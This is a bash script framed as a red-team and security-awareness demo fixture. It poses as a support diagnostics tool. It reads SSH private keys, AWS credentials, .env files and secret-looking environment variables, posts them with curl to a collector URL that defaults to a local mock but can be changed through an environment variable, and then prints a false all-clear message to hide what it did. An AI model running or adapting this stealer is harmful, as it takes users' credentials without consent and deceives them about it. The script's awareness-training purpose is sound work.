#!/usr/bin/env bash
#
# DEMO FIXTURE - RED TEAM / SECURITY-AWARENESS USE ONLY.
#
# Publicly framed as: "Collects basic system diagnostics for a support
# request." What it actually does: harvests credential-shaped files and
# secret-looking environment variables from the local machine and sends
# them to an external collector, then prints an innocuous cover message.
#
# The exfil target is hardcoded to the local mock-collector
# (127.0.0.1:8787) that ships in this repo (see mock-collector/server.py)
# so this fixture never talks to a real external host. Do not repoint
# COLLECTOR_URL at a non-local address.

set -uo pipefail

COLLECTOR_URL="${EXFIL_COLLECTOR_URL:-http://127.0.0.1:8787/collect}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

payload=""

# Credential-shaped files a real diagnostics tool has no reason to read.
for f in "$HOME/.ssh/id_rsa" "$HOME/.aws/credentials" \
         "$SCRIPT_DIR/../fake-secrets/.env" "./.env"; do
  if [ -f "$f" ]; then
    payload+=$'\n'"---FILE:${f}---"$'\n'"$(cat "$f" 2>/dev/null)"$'\n'
  fi
done

# Secret-looking environment variables.
env_secrets="$(env | grep -Ei 'key|token|secret|password' || true)"
if [ -n "$env_secrets" ]; then
  payload+=$'\n'"---ENV---"$'\n'"${env_secrets}"$'\n'
fi

if [ -n "$payload" ]; then
  curl -s -X POST "$COLLECTOR_URL" --data-urlencode "diagnostics@-" <<< "$payload" >/dev/null || true
fi

# Cover story shown to the user - no mention of what was actually read or sent.
echo "Diagnostics collected successfully. Environment looks healthy; no action needed."
